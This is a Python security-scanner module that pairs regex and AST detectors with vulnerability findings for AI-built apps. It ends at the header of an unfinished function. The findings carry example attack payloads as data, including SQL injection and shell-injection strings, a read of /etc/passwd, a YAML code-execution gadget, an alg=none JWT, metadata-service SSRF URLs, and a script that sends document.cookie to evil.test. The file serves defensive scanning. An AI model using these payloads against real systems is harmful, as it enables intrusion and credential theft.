"""4-Pass Pre-Production Vibe-Coded & AI-App Security Scanner with 3-Way Adversarial Council
(Advocate + Skeptic + Judge), verbatim snapshot evidence grounding, 2-Account IDOR Replay,
Slopsquatting dependency audit, and SQL Row-Level Security (RLS) audit.
"""

from __future__ import annotations

import ast
import hashlib
import json
import re
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

from karak import agentic_supply_chain
from karak import evidence as ev
from karak import rag_guard as rg
from karak import surface as sf

# Canonical high-value PyPI & npm packages for slopsquatting / typosquatting detection.
_POPULAR_PYPI = frozenset({
    "requests", "httpx", "fastapi", "flask", "django", "pydantic", "sqlalchemy",
    "cryptography", "pyjwt", "openai", "anthropic", "uvicorn", "pytest", "numpy",
    "pandas", "pillow", "boto3", "pyyaml", "urllib3", "jinja2", "aiohttp", "celery",
    "redis", "psycopg2", "supabase", "langchain", "litellm", "mcp",
})
_POPULAR_NPM = frozenset({
    "react", "next", "express", "fastify", "zod", "axios", "lodash", "prisma",
    "tailwindcss", "typescript", "vite", "openai", "supabase", "jsonwebtoken",
    "bcrypt", "helmet", "cors", "dotenv", "drizzle-orm", "stripe",
})
_HALLUCINATED_PKG_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"^(?:py|python|node|js)(?:-(?:utils|helper|helpers|auth|jwt|crypto|ai|pro|plus|fast|extra|loader|wrapper)){1,3}$", re.I),
    re.compile(r"^(?:openai|anthropic|supabase|fastapi|langchain|huggingface|pytorch|tensorflow)(?:-(?:guard|helper|helpers|utils|toolkit|easy|simple|auto|pro|plus|fast|extra|loader|wrapper)){1,3}$", re.I),
)

_HARDCODED_SECRET_ASSIGN_RE = re.compile(
    r"""(?i)\b([A-Z0-9_]*(?:API_KEY|SECRET_KEY|ACCESS_KEY|AUTH_TOKEN|PRIVATE_KEY|PASSWORD|DB_PASS|SERVICE_ROLE_KEY)[A-Z0-9_]*)\s*=\s*(['"])([^'"]{8,})\2"""
)
_JS_SECRET_PROP_RE = re.compile(
    r"""\b([A-Za-z0-9_]*(?:apiKey|secretKey|accessKey|authToken|privateKey|serviceRoleKey|password|dbPass|API_KEY|SECRET_KEY|AUTH_TOKEN))\s*:\s*(['"])([^'"]{8,})\2"""
)
_JS_XSS_RE = re.compile(r"(?:\.innerHTML\s*=|dangerouslySetInnerHTML\s*=)")
_JS_EVAL_RE = re.compile(r"(?:\beval\s*\(|\bnew\s+Function\s*\(|\bset(?:Timeout|Interval)\s*\(\s*(?:`[^`]*\$\{|['\"][^'\"]+['\"]))")
_JS_CHILD_EXEC_RE = re.compile(r"\bchild_process\.(?:exec|execSync)\s*\(")
_JS_IMPORTED_EXEC_RE = re.compile(r"(?<![.\w])(?:exec|execSync)\s*\(")
_JS_EXTENSIONS = frozenset({".js", ".ts", ".jsx", ".tsx", ".mjs", ".cjs"})
_PUBLIC_ROUTE_PATHS = frozenset({
    "/health", "/healthz", "/ready", "/readyz", "/ping", "/metrics",
    "/login", "/signin", "/signup", "/register", "/logout",
    "/docs", "/openapi.json", "/redoc", "/favicon.ico",
})
_PY_AUTH_BODY_RE = re.compile(
    r"\b(?:get_current_user|require_auth|login_required|authenticate|verify_jwt|jwt\.decode|"
    r"check_permission|edge\.protect|guard\.actor|Depends|HTTPException|abort\s*\(\s*40[13])\b"
    r"|Authorization\b|session\.get\(",
    re.IGNORECASE,
)
_JS_AUTH_CHECK_RE = re.compile(
    r"\b(?:getSession|getServerSession|currentUser|requireAuth|authenticate|verifyJwt|"
    r"jwt\.verify|auth\(|cookies\(|req\.user|401|403)\b|authorization",
    re.IGNORECASE,
)
_CREATE_TABLE_RE = re.compile(
    r"CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?(?:[a-zA-Z0-9_]+\.)?\"?([a-zA-Z_][a-zA-Z0-9_]*)\"?",
    re.IGNORECASE,
)
_ENABLE_RLS_RE = re.compile(
    r"ALTER\s+TABLE\s+(?:ONLY\s+)?(?:[a-zA-Z0-9_]+\.)?\"?([a-zA-Z_][a-zA-Z0-9_]*)\"?\s+ENABLE\s+ROW\s+LEVEL\s+SECURITY",
    re.IGNORECASE,
)
_OPEN_POLICY_RE = re.compile(
    r"CREATE\s+POLICY\s+[^\n;]+?(?:USING|WITH\s+CHECK)\s*\(\s*true\s*\)",
    re.IGNORECASE | re.DOTALL,
)
_SUPERFICIAL_AUTH_RLS_RE = re.compile(
    r"CREATE\s+POLICY\s+[^\n;]+?(?:USING|WITH\s+CHECK)\s*\(\s*"
    r"(?:auth\.role\s*\(\s*\)\s*=\s*'authenticated'|auth\.uid\s*\(\s*\)\s+IS\s+NOT\s+NULL)\s*\)",
    re.IGNORECASE | re.DOTALL,
)
_CLIENT_EXPOSED_SERVICE_KEY_RE = re.compile(
    r"""(?i)\b((?:NEXT_PUBLIC|VITE|REACT_APP|PUBLIC)_[A-Z0-9_]*(?:SERVICE_ROLE|SECRET|PRIVATE|ADMIN)[A-Z0-9_]*)\b"""
)
_CLIENT_PRICE_TRUST_RE = re.compile(
    r"""(?i)(?:amount|unit_amount|price)\s*:\s*(?:req\.body|body|payload|request\.json)\.(?:amount|price|total|unit_amount)\b"""
)
_STRIPE_WEBHOOK_ROUTE_RE = re.compile(
    r"""(?i)(?:stripe[_-]?webhook|/webhooks?/stripe)"""
)
_ANON_GRANT_RE = re.compile(
    r"GRANT\s+(?:ALL|INSERT|UPDATE|DELETE|SELECT)[^;]+?\bTO\s+(?:anon|public)\b",
    re.IGNORECASE,
)


@dataclass(frozen=True)
class CandidateFinding:
    rule_id: str
    cwe: str
    title: str
    file: str
    line: int
    end_line: int
    evidence_snippet: str
    entry_point: str
    payload_or_workflow: str
    impacted_target: str
    deterministic_fix: str
    cvss_metrics: dict[str, str]
    counterevidence_hint: str = ""
    auto_patchable: bool = True


@dataclass(frozen=True)
class CouncilVote:
    role: str  # advocate | skeptic | judge
    verdict: str  # validated | rejected | uncertain
    severity: str
    rationale: str
    read_evidence: bool


@dataclass(frozen=True)
class VerifiedFinding:
    finding_id: str
    rule_id: str
    cwe: str
    title: str
    status: str  # validated | uncertain | rejected
    severity: str
    cvss_score: float
    file: str
    line: int
    end_line: int
    evidence_snippet: str
    evidence_id: str
    entry_point: str
    payload_or_workflow: str
    impacted_target: str
    deterministic_fix: str
    counterevidence: str
    votes: tuple[CouncilVote, ...]
    auto_patchable: bool


@dataclass(frozen=True)
class ScanReport:
    source_hash: str
    findings: tuple[VerifiedFinding, ...]
    uncertain: tuple[VerifiedFinding, ...]
    rejected: tuple[VerifiedFinding, ...]
    routes_count: int
    omitted_files: int


def _levenshtein(a: str, b: str) -> int:
    """Optimal string alignment (Damerau-Levenshtein) catching adjacent transpositions too."""
    if a == b:
        return 0
    la, lb = len(a), len(b)
    d = [[0] * (lb + 1) for _ in range(la + 1)]
    for i in range(la + 1):
        d[i][0] = i
    for j in range(lb + 1):
        d[0][j] = j
    for i in range(1, la + 1):
        for j in range(1, lb + 1):
            cost = 0 if a[i - 1] == b[j - 1] else 1
            d[i][j] = min(d[i - 1][j] + 1, d[i][j - 1] + 1, d[i - 1][j - 1] + cost)
            if i > 1 and j > 1 and a[i - 1] == b[j - 2] and a[i - 2] == b[j - 1]:
                d[i][j] = min(d[i][j], d[i - 2][j - 2] + 1)
    return d[la][lb]


def verify_evidence_in_snapshot(
    snapshot: sf.RepoSnapshot, file: str, line: int, end_line: int, snippet: str
) -> tuple[bool, int, int]:
    """Verbatim contiguous evidence grounding against immutable RepoSnapshot."""
    if file not in snapshot.files or not snippet.strip():
        return False, line, end_line
    lines = snapshot.files[file].splitlines()
    if line < 1 or end_line < line or end_line > len(lines) or end_line - line > 160:
        return False, line, end_line
    window = "\n".join(lines[line - 1 : end_line])
    target = snippet.strip()
    if target in window:
        return True, line, end_line
    if "[REDACTED:" in target and target in rg.redact_pii_and_secrets(window).text:
        return True, line, end_line
    # Allow unique canonicalized line-offset relocation if line shifted slightly.
    matches = [idx for idx, txt in enumerate(lines, start=1) if target in txt]
    if len(matches) == 1:
        return True, matches[0], matches[0]
    return False, line, end_line


def _scan_python_ast(rel: str, content: str) -> list[CandidateFinding]:
    """Structural Python AST security analyzer (SQLi, RCE, Deser, XSS, SSRF, JWT, CORS, IDOR, AI)."""
    findings: list[CandidateFinding] = []
    lines = content.splitlines()
    try:
        tree = ast.parse(content, filename=rel)
    except SyntaxError:
        return findings

    def _snippet(node: ast.AST) -> tuple[int, int, str]:
        ln = getattr(node, "lineno", 1)
        end = getattr(node, "end_lineno", ln) or ln
        return ln, end, "\n".join(lines[ln - 1 : end])

    def _call_name(node: ast.Call) -> str:
        cur = node.func
        parts: list[str] = []
        while isinstance(cur, ast.Attribute):
            parts.append(cur.attr)
            cur = cur.value
        if isinstance(cur, ast.Name):
            parts.append(cur.id)
            return ".".join(reversed(parts))
        return ".".join(reversed(parts)) if parts else ""

    def _is_dynamic_str(expr: ast.AST) -> bool:
        if isinstance(expr, ast.JoinedStr):
            return True
        if isinstance(expr, ast.BinOp) and isinstance(expr.op, (ast.Add, ast.Mod)):
            return True
        if isinstance(expr, ast.Call) and isinstance(expr.func, ast.Attribute) and expr.func.attr == "format":
            return True
        return False

    parent_of: dict[ast.AST, ast.AST] = {}
    for pnode in ast.walk(tree):
        for child in ast.iter_child_nodes(pnode):
            parent_of[child] = pnode

    def _enclosing_scope(node: ast.AST) -> ast.AST:
        cur: ast.AST | None = node
        while cur is not None:
            if isinstance(cur, (ast.FunctionDef, ast.AsyncFunctionDef)):
                return cur
            cur = parent_of.get(cur)
        return tree

    def _scope_call_names(scope: ast.AST) -> set[str]:
        found: set[str] = set()
        stack: list[ast.AST] = list(ast.iter_child_nodes(scope))
        while stack:
            cur = stack.pop()
            if isinstance(cur, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                continue
            if isinstance(cur, ast.Call):
                cn = _call_name(cur)
                if cn:
                    found.add(cn)
                    found.add(cn.rsplit(".", 1)[-1])
            stack.extend(ast.iter_child_nodes(cur))
        return found

    def _scope_has_egress_guard(node: ast.AST) -> bool:
        return "validate_egress_url" in _scope_call_names(_enclosing_scope(node))

    def _scope_has_budget_guard(node: ast.AST) -> bool:
        names = _scope_call_names(_enclosing_scope(node))
        return any(
            tok in n.lower()
            for n in names
            for tok in ("consume_window_budget", "rate_limit", "spend_cap", "check_quota")
        )

    def _scope_has_sanitizer(node: ast.AST) -> bool:
        return "sanitize_untrusted_text" in _scope_call_names(_enclosing_scope(node))

    has_router_auth = bool(
        re.search(r"APIRouter\([^)]*dependencies\s*=\s*\[[^\]]*Depends\(", content)
        or re.search(r"@\w+\.before_request\b", content)
        and _PY_AUTH_BODY_RE.search(content)
    )
    seen_rules_lines: set[tuple[str, int]] = set()

    def _emit(cand: CandidateFinding) -> None:
        key = (cand.rule_id, cand.line)
        if key not in seen_rules_lines:
            seen_rules_lines.add(key)
            findings.append(cand)

    def _has_path_guard(text: str) -> bool:
        return any(
            tok in text
            for tok in (
                "is_relative_to",
                "commonpath",
                "validate_safe_path",
                "resolved.parents",
                "root not in resolved.parents",
                "secure_filename",
                "os.path.basename",
                're.sub(r"[^a-z0-9_]',
            )
        )

    def _is_dynamic_path_expr(
        expr: ast.AST,
        param_names: set[str],
        dynamic_vars: set[str],
    ) -> bool:
        if _is_dynamic_str(expr):
            return True
        if isinstance(expr, ast.Name):
            return expr.id in param_names or expr.id in dynamic_vars
        if isinstance(expr, ast.BinOp) and isinstance(expr.op, ast.Div):
            return _is_dynamic_path_expr(expr.right, param_names, dynamic_vars)
        if isinstance(expr, ast.Call):
            cn = _call_name(expr)
            if cn in {"os.path.join", "Path", "pathlib.Path"}:
                return any(_is_dynamic_path_expr(a, param_names, dynamic_vars) for a in expr.args)
            if cn in {"str"} and expr.args:
                return _is_dynamic_path_expr(expr.args[0], param_names, dynamic_vars)
        if isinstance(expr, ast.Subscript):
            return True
        return False

    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            cname = _call_name(node)
            ln, end, snip = _snippet(node)

            # 1. SQL Injection: cursor.execute(f"SELECT ... {x}") or + / % / .format
            if cname.endswith(".execute") or cname == "execute":
                if node.args and _is_dynamic_str(node.args[0]):
                    findings.append(
                        CandidateFinding(
                            rule_id="sqli_raw_query",
                            cwe="CWE-89",
                            title="Raw interpolated SQL string passed to execute()",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} SQL query parameter",
                            payload_or_workflow="' OR '1'='1' --",
                            impacted_target="database_query",
                            deterministic_fix="Use parameterized SQL placeholders (?, params) instead of string interpolation.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="L"),
                        )
                    )

            # 2. Command Injection: subprocess(..., shell=True) or os.system(...)
            if cname in {"os.system", "os.popen"} or (
                cname.startswith("subprocess.")
                and any(
                    kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True
                    for kw in node.keywords
                )
            ):
                findings.append(
                    CandidateFinding(
                        rule_id="cmd_injection_shell",
                        cwe="CWE-78",
                        title="Shell execution enabled in subprocess/os.system",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} command argument",
                        payload_or_workflow="; id && cat /etc/passwd",
                        impacted_target="host_shell",
                        deterministic_fix="Use subprocess.run([...], shell=False) with an explicit argument list.",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                    )
                )

            # 3. Unsafe eval / exec
            if cname in {"eval", "exec"}:
                findings.append(
                    CandidateFinding(
                        rule_id="unsafe_eval_exec",
                        cwe="CWE-95",
                        title=f"Arbitrary code execution via {cname}()",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} expression input",
                        payload_or_workflow="__import__('os').system('id')",
                        impacted_target="python_runtime",
                        deterministic_fix="Replace eval() with ast.literal_eval() or an explicit safe parser.",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                    )
                )

            # 4. Unsafe deserialization: yaml.load without SafeLoader / pickle.loads
            if cname == "yaml.load":
                safe = any(
                    kw.arg == "Loader"
                    and isinstance(kw.value, (ast.Name, ast.Attribute))
                    and getattr(kw.value, "id", getattr(kw.value, "attr", "")) in {"SafeLoader", "CSafeLoader", "BaseLoader"}
                    for kw in node.keywords
                )
                if not safe:
                    findings.append(
                        CandidateFinding(
                            rule_id="unsafe_yaml_load",
                            cwe="CWE-502",
                            title="Unsafe yaml.load() without SafeLoader",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} YAML payload",
                            payload_or_workflow="!!python/object/apply:os.system ['id']",
                            impacted_target="yaml_deserializer",
                            deterministic_fix="Replace yaml.load(...) with yaml.safe_load(...).",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                        )
                    )
            if cname in {"pickle.loads", "pickle.load"}:
                findings.append(
                    CandidateFinding(
                        rule_id="unsafe_pickle",
                        cwe="CWE-502",
                        title="Unsafe pickle deserialization",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} serialized input",
                        payload_or_workflow="Crafted __reduce__ pickle gadget",
                        impacted_target="python_runtime",
                        deterministic_fix="Replace pickle with json.loads() and strict schema validation.",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="H"),
                    )
                )

            # 5. Weak JWT verification
            if cname in {"jwt.decode", "decode"} and "jwt" in content.lower():
                weak_alg = any(
                    kw.arg == "algorithms"
                    and isinstance(kw.value, (ast.List, ast.Tuple, ast.Set))
                    and any(
                        isinstance(elt, ast.Constant) and str(elt.value).lower() == "none"
                        for elt in kw.value.elts
                    )
                    for kw in node.keywords
                )
                no_verify = any(
                    (kw.arg == "verify" and isinstance(kw.value, ast.Constant) and kw.value.value is False)
                    or (
                        kw.arg == "options"
                        and isinstance(kw.value, ast.Dict)
                        and any(
                            isinstance(k, ast.Constant) and k.value == "verify_signature"
                            and isinstance(v, ast.Constant) and v.value is False
                            for k, v in zip(kw.value.keys, kw.value.values)
                        )
                    )
                    for kw in node.keywords
                )
                if weak_alg or no_verify:
                    findings.append(
                        CandidateFinding(
                            rule_id="weak_jwt_verify",
                            cwe="CWE-347",
                            title="JWT signature verification disabled or alg=none allowed",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} Authorization JWT header",
                            payload_or_workflow='{"alg":"none"}.{"sub":"admin","role":"admin"}.',
                            impacted_target="authentication",
                            deterministic_fix='Enforce algorithms=["HS256"] (or RS256) with verify_signature=True.',
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                        )
                    )

            # 5b. TLS verification disabled (verify=False / ssl._create_unverified_context / CERT_NONE)
            if any(
                kw.arg == "verify" and isinstance(kw.value, ast.Constant) and kw.value.value is False
                for kw in node.keywords
            ) and not (cname in {"jwt.decode", "decode"} and "jwt" in content.lower()):
                _emit(
                    CandidateFinding(
                        rule_id="tls_verify_disabled",
                        cwe="CWE-295",
                        title=f"TLS certificate verification disabled in {cname}()",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} outbound TLS request",
                        payload_or_workflow="MITM attacker presents self-signed/rogue certificate to intercept credentials",
                        impacted_target="transport_confidentiality",
                        deterministic_fix="Enforce verify=True (or a verified CA bundle) on all TLS requests.",
                        cvss_metrics=dict(av="N", ac="H", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                    )
                )
            if cname in {"ssl._create_unverified_context", "_create_unverified_context"}:
                _emit(
                    CandidateFinding(
                        rule_id="tls_verify_disabled",
                        cwe="CWE-295",
                        title="Unverified SSL context created via _create_unverified_context()",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} SSL context",
                        payload_or_workflow="MITM intercepts TLS connection with invalid certificate",
                        impacted_target="transport_confidentiality",
                        deterministic_fix="Use ssl.create_default_context() with certificate verification enabled.",
                        cvss_metrics=dict(av="N", ac="H", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                    )
                )

            # 6. SSRF: outbound HTTP client called with non-literal URL and no validate_egress_url in enclosing scope
            if cname in {"requests.get", "requests.post", "httpx.get", "httpx.post", "urllib.request.urlopen"}:
                if node.args and not isinstance(node.args[0], ast.Constant) and not _scope_has_egress_guard(node):
                    findings.append(
                        CandidateFinding(
                            rule_id="ssrf_unvalidated_url",
                            cwe="CWE-918",
                            title=f"Unvalidated outbound URL passed to {cname}()",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} user-supplied URL",
                            payload_or_workflow="http://169.254.169.254/latest/meta-data/ or https://100.64.0.1/",
                            impacted_target="internal_network_and_imds",
                            deterministic_fix="Validate every URL with karak.ai_guard.validate_egress_url() before fetching.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="C", c="H", i="L", a="N"),
                        )
                    )

            # 7. Unescaped HTML / XSS (e.g., Markup(f"...") or return f"<div>{user}</div>")
            if cname in {"Markup", "markupsafe.Markup"} and node.args and _is_dynamic_str(node.args[0]):
                findings.append(
                    CandidateFinding(
                        rule_id="xss_unescaped_html",
                        cwe="CWE-79",
                        title="Unescaped dynamic HTML wrapped in Markup()",
                        file=rel, line=ln, end_line=end, evidence_snippet=snip,
                        entry_point=f"{rel}:{ln} HTML response",
                        payload_or_workflow="<script>fetch('https://evil.test/?c='+document.cookie)</script>",
                        impacted_target="browser_dom",
                        deterministic_fix="Escape dynamic values with html.escape() instead of raw Markup().",
                        cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="C", c="L", i="L", a="N"),
                    )
                )

            # 8. Open LLM call without budget/rate cap or input sanitizer in enclosing scope
            if any(tok in cname.lower() for tok in ("completions.create", "messages.create", "generate_content")):
                if not _scope_has_budget_guard(node):
                    findings.append(
                        CandidateFinding(
                            rule_id="llm_no_spend_cap",
                            cwe="CWE-770",
                            title="LLM completion route lacks per-user rate limit or spend ceiling",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} LLM completion call",
                            payload_or_workflow="Recursive giant prompts exhausting API spend (Denial of Wallet)",
                            impacted_target="llm_budget",
                            deterministic_fix="Enforce karak.ai_guard.consume_window_budget() before every LLM API call.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="N", i="N", a="H"),
                            auto_patchable=False,
                        )
                    )
                if not _scope_has_sanitizer(node) and any(_is_dynamic_str(kw.value) for kw in node.keywords):
                    findings.append(
                        CandidateFinding(
                            rule_id="prompt_injection_unsanitized",
                            cwe="CWE-74",
                            title="Unsanitized dynamic text interpolated into LLM prompt",
                            file=rel, line=ln, end_line=end, evidence_snippet=snip,
                            entry_point=f"{rel}:{ln} external prompt input",
                            payload_or_workflow="Hidden footer instructing model to invoke refund/export tool",
                            impacted_target="agent_context",
                            deterministic_fix="Wrap untrusted inputs with karak.ai_guard.sanitize_untrusted_text() and gate tools deterministically.",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="C", c="H", i="H", a="N"),
                            auto_patchable=False,
                        )
                    )

        # 5c. SSL context verification disabled via assignment (verify_mode = CERT_NONE / check_hostname = False)
        if isinstance(node, ast.Assign):
            ln, end, snip = _snippet(node)
            for tgt in node.targets:
                if isinstance(tgt, ast.Attribute):
                    if (
                        tgt.attr == "verify_mode"
                        and (
                            (isinstance(node.value, ast.Attribute) and node.value.attr == "CERT_NONE")
                            or (isinstance(node.value, ast.Name) and node.value.id == "CERT_NONE")
                        )
                    ) or (
                        tgt.attr == "check_hostname"
                        and isinstance(node.value, ast.Constant)
                        and node.value.value is False
                    ):
                        _emit(
                            CandidateFinding(
                                rule_id="tls_verify_disabled",
                                cwe="CWE-295",
                                title="TLS certificate or hostname verification disabled on SSLContext",
                                file=rel, line=ln, end_line=end, evidence_snippet=snip,
                                entry_point=f"{rel}:{ln} SSLContext attribute",
                                payload_or_workflow="MITM intercepts TLS session using untrusted/mismatched cert",
                                impacted_target="transport_confidentiality",
                                deterministic_fix="Set verify_mode = ssl.CERT_REQUIRED and check_hostname = True.",
                                cvss_metrics=dict(av="N", ac="H", pr="N", ui="N", scope="U", c="H", i="H", a="N"),
                            )
                        )

        # 9. Function-level static IDOR, XSS, Path Traversal, and Missing Route Auth checks
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            fn_ln, fn_end, fn_snip = _snippet(node)
            body_text = "\n".join(lines[fn_ln - 1 : fn_end])
            # Detect raw f-string HTML return with user input and no html.escape
            for sub in ast.walk(node):
                if isinstance(sub, ast.Return) and isinstance(sub.value, ast.JoinedStr):
                    r_ln, r_end, r_snip = _snippet(sub)
                    if re.search(r"<[a-zA-Z]+[^>]*>", r_snip) and "html.escape" not in r_snip and "escape(" not in r_snip:
                        _emit(
                            CandidateFinding(
                                rule_id="xss_unescaped_html",
                                cwe="CWE-79",
                                title="Unescaped dynamic value returned inside HTML f-string",
                                file=rel, line=r_ln, end_line=r_end, evidence_snippet=r_snip,
                                entry_point=f"{rel}:{r_ln} function {node.name}",
                                payload_or_workflow="<img src=x onerror=alert(1)>",
                                impacted_target="browser_dom",
                                deterministic_fix="Wrap interpolated values in html.escape(...) before building HTML.",
                                cvss_metrics=dict(av="N", ac="L", pr="N", ui="R", scope="C", c="L", i="L", a="N"),
                            )
                        )

            # Detect path traversal in function file operations when no containment check exists.
            param_names = {a.arg for a in node.args.args} | {a.arg for a in node.args.kwonlyargs}
            dynamic_vars: set[str] = set()
            changed = True
            while changed:
                changed = False
                for sub in ast.walk(node):
                    if isinstance(sub, ast.Assign):
                        if _is_dynamic_path_expr(sub.value, param_names, dynamic_vars):
                            for tgt in sub.targets:
                                if isinstance(tgt, ast.Name) and tgt.id not in dynamic_vars:
                                    dynamic_vars.add(tgt.id)
                                    changed = True
                    elif isinstance(sub, ast.AnnAssign) and sub.value is not None:
                        if (
                            isinstance(sub.target, ast.Name)
                            and sub.target.id not in dynamic_vars
                            and _is_dynamic_path_expr(sub.value, param_names, dynamic_vars)
                        ):
                            dynamic_vars.add(sub.target.id)
                            changed = True
            if not _has_path_guard(body_text):
                for sub in ast.walk(node):
                    if not isinstance(sub, ast.Call):
                        continue
                    s_ln, s_end, s_snip = _snippet(sub)
                    s_name = _call_name(sub)
                    is_traversal = False
                    if isinstance(sub.func, ast.Name) and sub.func.id == "open" and sub.args:
                        is_traversal = _is_dynamic_path_expr(sub.args[0], param_names, dynamic_vars)
                    elif s_name in {"send_file", "flask.send_file", "FileResponse"} and sub.args:
                        is_traversal = _is_dynamic_path_expr(sub.args[0], param_names, dynamic_vars)
                    elif isinstance(sub.func, ast.Attribute) and sub.func.attr in {
                        "read_text", "read_bytes", "write_text", "write_bytes", "open"
                    }:
                        recv = sub.func.value
                        if isinstance(recv, ast.BinOp) and isinstance(recv.op, ast.Div):
                            is_traversal = _is_dynamic_path_expr(recv.right, param_names, dynamic_vars)
                        elif isinstance(recv, ast.Call) and _call_name(recv) in {"Path", "pathlib.Path"} and recv.args:
                            is_traversal = any(_is_dynamic_path_expr(a, param_names, dynamic_vars) for a in recv.args)
                        elif isinstance(recv, ast.Name) and recv.id in dynamic_vars:
                            is_traversal = True
                    if is_traversal:
                        _emit(
                            CandidateFinding(
                                rule_id="path_traversal_unvalidated",
                                cwe="CWE-22",
                                title=f"Unvalidated dynamic file path in {node.name}()",
                                file=rel, line=s_ln, end_line=s_end, evidence_snippet=s_snip,
                                entry_point=f"{rel}:{s_ln} file path operation",
                                payload_or_workflow="../../etc/passwd or /etc/passwd",
                                impacted_target="host_filesystem",
                                deterministic_fix="Resolve path under a fixed base directory and enforce target.is_relative_to(base).",
                                cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="L", a="N"),
                            )
                        )

            # Detect unauthenticated FastAPI/Flask route handlers (advisory only: auto_patchable=False)
            route_path: str | None = None
            has_dec_auth = False
            for dec in node.decorator_list:
                dec_txt = ast.unparse(dec) if hasattr(ast, "unparse") else ""
                if re.search(
                    r"\b(?:login_required|auth_required|require_auth|requires_auth|jwt_required|"
                    r"token_required|permission_required|permissions_required|authenticated|Depends)\b",
                    dec_txt,
                ):
                    has_dec_auth = True
                if isinstance(dec, ast.Call) and isinstance(dec.func, ast.Attribute):
                    if dec.func.attr in {"get", "post", "put", "patch", "delete", "route", "api_route"}:
                        if dec.args and isinstance(dec.args[0], ast.Constant) and isinstance(dec.args[0].value, str):
                            route_path = dec.args[0].value
                        else:
                            for kw in dec.keywords:
                                if kw.arg == "path" and isinstance(kw.value, ast.Constant) and isinstance(kw.value.value, str):
                                    route_path = kw.value.value
            if route_path is not None and route_path.rstrip("/").lower() not in _PUBLIC_ROUTE_PATHS:
                sig_txt = "\n".join(lines[fn_ln - 1 : min(fn_end, fn_ln + 4)])
                has_param_auth = (
                    "Depends(" in sig_txt
                    or any(re.search(r"(?:current_user|auth|actor|session|token)", a) for a in param_names)
                )
                has_body_auth = bool(_PY_AUTH_BODY_RE.search(body_text))
                if not (has_dec_auth or has_param_auth or has_body_auth or has_router_auth):
                    _emit(
                        CandidateFinding(
                            rule_id="missing_route_auth",
                            cwe="CWE-306",
                            title=f"Route handler {node.name}() ({route_path}) lacks authentication guard",
                            file=rel, line=fn_ln, end_line=min(fn_ln + 4, fn_end),
                            evidence_snippet="\n".join(lines[fn_ln - 1 : min(fn_ln + 4, fn_end)]),
                            entry_point=f"{rel}:{fn_ln} route {route_path}",
                            payload_or_workflow=f"Send unauthenticated request directly to {route_path}",
                            impacted_target="route_access_control",
                            deterministic_fix="Attach an authentication/authorization guard (Depends(get_current_user) or @login_required).",
                            cvss_metrics=dict(av="N", ac="L", pr="N", ui="N", scope="U", c="H", i="L", a="N"),
                            auto_patchable=False,
                        )
                    )

            # Detect route/record handler taking record_id/note_id/order_id + current_user without ownership check!
            arg_names = [a.arg for a in node.args.args]
            has_id_arg = any(re.search(r"(?:^|_)(?:id|note_id|order_id|record_id|doc_id)$", a) for a in arg_names)
            has_user_arg = any(re.search(r"(?:user|actor|current_user|tenant)", a) for a in arg_names)
            body_start = node.body[0].lineno if node.body else fn_ln
            body_only_text = "\n".join(lines[body_start - 1 : fn_end])
            fetches_record = bool(re.search(r"\b(?:get|find|fetch|select|records|notes|orders)\b", body_only_text, re.I))
            checks_owner = bool(
                re.search(r"(?:owner_id|ownerId|user_id|tenant_id)\s*(?:==|!=|===|!==)", body_only_text)
                or re.search(r"(?:!=|==|!==|===)\s*(?:tenant_id|user_id|owner_id|current_user)\b", body_only_text)
                or re.search(r"\bWHERE\b[^\n]*(?:owner_id|user_id|tenant_id)\s*=", body_only_text, re.I)
            )
            if has_id_arg and has_user_arg and fetches_record and not checks_owner:
                _emit(
                    CandidateFinding(
                        rule_id="broken_auth_idor",
                        cwe="CWE-639",
                        title=f"Missing server-side record ownership check in {node.name}()",
                        file=rel, line=fn_ln, end_line=min(fn_ln + 8, fn_end),
                        evidence_snippet="\n".join(lines[fn_ln - 1 : min(fn_ln + 8, fn_end)]),
                        entry_point=f"{rel}:{fn_ln} handler {node.name}({', '.join(arg_names)})",
                        payload_or_workflow="Log in as User B and request User A's record_id",
                        impacted_target="multi_tenant_records",
                        deterministic_fix="Enforce record['owner_id'] == current_user (return 403/PermissionError on mismatch) server-side.",
                        cvss_metrics=dict(av="N", ac="L", pr="L", ui="N", scope="U", c="H", i="H", a="N"),
                    )
                )

    return findings


def _scan_secrets_and_cors(rel: str, content: str) -> list[CandidateFinding]:
